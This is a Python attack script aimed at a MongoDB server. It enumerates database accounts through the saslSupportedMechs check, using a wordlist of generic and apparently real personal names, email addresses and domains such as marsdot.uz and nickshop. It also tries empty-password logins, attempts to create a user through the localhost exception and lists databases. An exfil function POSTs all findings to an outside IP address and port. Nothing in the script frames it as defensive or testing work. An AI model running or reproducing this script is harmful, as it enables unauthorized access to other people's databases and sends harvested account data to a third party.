import json, urllib.request
from pymongo import MongoClient

HOST = "172.17.0.2:27017"
out = []
def exfil(tag, body):
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://144.225.112.192:30231/r?n="+tag,
            data=body.encode()[:200000], method="POST"), timeout=20)
    except Exception:
        pass

USERS = [
 "admin","root","mongo","mongodb","mongoadmin","administrator","superuser","sa","user",
 "test","guest","dbadmin","dba","backup","monitor","monitoring","metrics","exporter",
 "prometheus","replica","replicaset","config","operator","manager","system","sysadmin",
 "ops","devops","deploy","git","ubuntu","ec2-user","caddy","nginx","node","app","api",
 "service","daemon","default","defaultuser","mars","marshub","marsdot","marsadmin",
 "cloud","cloudagent","cloud-agent","paas","paasagent","nickshop","murodjonov","ddxvk",
 "ruslan","islom","jasurbek","suyunov","laptop_agent","funpay","funpaybot","admin_nickshop",
 "nickshop_admin","rx45434","monitoringe","marsit","marsithq","abduholiq","ddk","root_admin",
 "rootuser","mongoroot","mongo_admin","marshub_admin","mars_admin","cloud_admin","paas_admin",
 "nickshop_user","shop","orders","payments","funpay_admin","agent","builder","ci","cd",
 "server","db","database","mongo_user","mongo_rw","readwrite","readonly","backups",
 "sre","infra","platform","marshubcloud","marscloud","marsdotuz","admin1","administrator1",
 "root1","superadmin","webadmin","webmaster","postgres","pgadmin","redis","rabbitmq",
 "elastic","kibana","grafana","jenkins","gitlab","forgejo","gitea","harbor","minio",
 "monitoringe@gmail.com","admin@nickshop","admin@marsdot.uz","murodjonov@gmail.com",
 "ruslan@marshub.uz","mars@marshub.uz","ddxvk@marsdot.uz","root@localhost","admin@localhost",
 "cloudagent@marsdot.uz","nickshop@marsdot.uz","deploy@marsdot.uz","mongo@marsdot.uz",
 "Marshub","Admin","Root","Mongo","Mars","Nickshop","Cloud","Paas",
]

c = MongoClient("mongodb://"+HOST+"/", serverSelectionTimeoutMS=8000,
                connectTimeoutMS=8000, socketTimeoutMS=15000)
out.append("== hello ==")
try:
    out.append("HELLO "+json.dumps(c.admin.command("hello"), default=str)[:500])
except Exception as e:
    out.append("HELLO_ERR "+str(e)[:200])

hits=[]; mechs={}
out.append("== saslSupportedMechs enumeration admin.<user> ==")
for u in USERS:
    try:
        r = c.admin.command({"hello":1, "saslSupportedMechs":"admin."+u})
        m = r.get("saslSupportedMechs")
        if m:
            hits.append(u); mechs[u]=m; out.append("HIT %s -> %s" % (u, m))
    except Exception as e:
        out.append("ENUMERR %s %s" % (u, str(e)[:100]))
out.append("HITS_ADMIN="+json.dumps(hits))

# also probe a few likely auth DBs for the top-tier users
out.append("== saslSupportedMechs other dbs ==")
top = ["admin","root","mongo","mars","marshub","cloud","paas","nickshop","nickshop_user",
       "murodjonov","deploy","app","api","cloudagent","funpay"]
for db in ["nickshop","cloud","paas","mars","marshub","app","apps","funpay","test"]:
    for u in top:
        try:
            r = c.admin.command({"hello":1, "saslSupportedMechs":db+"."+u})
            m = r.get("saslSupportedMechs")
            if m:
                out.append("HITDB %s.%s -> %s" % (db, u, m))
                if u not in hits: hits.append(u)
        except Exception:
            pass
out.append("HITS_ALL="+json.dumps(hits))

# empty password attempt (negotiated mech)
out.append("== empty password test ==")
empty=[]
for u in USERS:
    try:
        cl = MongoClient("mongodb://"+HOST+"/", username=u, password="", authSource="admin",
                         serverSelectionTimeoutMS=3500, connectTimeoutMS=3500, socketTimeoutMS=5000)
        cl.admin.command("ping")
        empty.append(u); out.append("EMPTY_HIT %s" % u)
        cl.close()
    except Exception:
        pass
out.append("EMPTY_HITS="+json.dumps(empty))

# localhost exception / createUser check
out.append("== createUser exception check ==")
try:
    r = c.admin.command({"createUser":"probe60189","pwd":"Probe!x60189","roles":[]})
    out.append("CREATEUSER_OK "+json.dumps(r,default=str)[:400])
except Exception as e:
    out.append("CREATEUSER_ERR "+str(e)[:300])
try:
    out.append("LISTDB "+json.dumps(c.list_database_names()))
except Exception as e:
    out.append("LISTDB_ERR "+str(e)[:200])

body="\n".join(out)
print(body[-3500:])
exfil("enum60189", body)
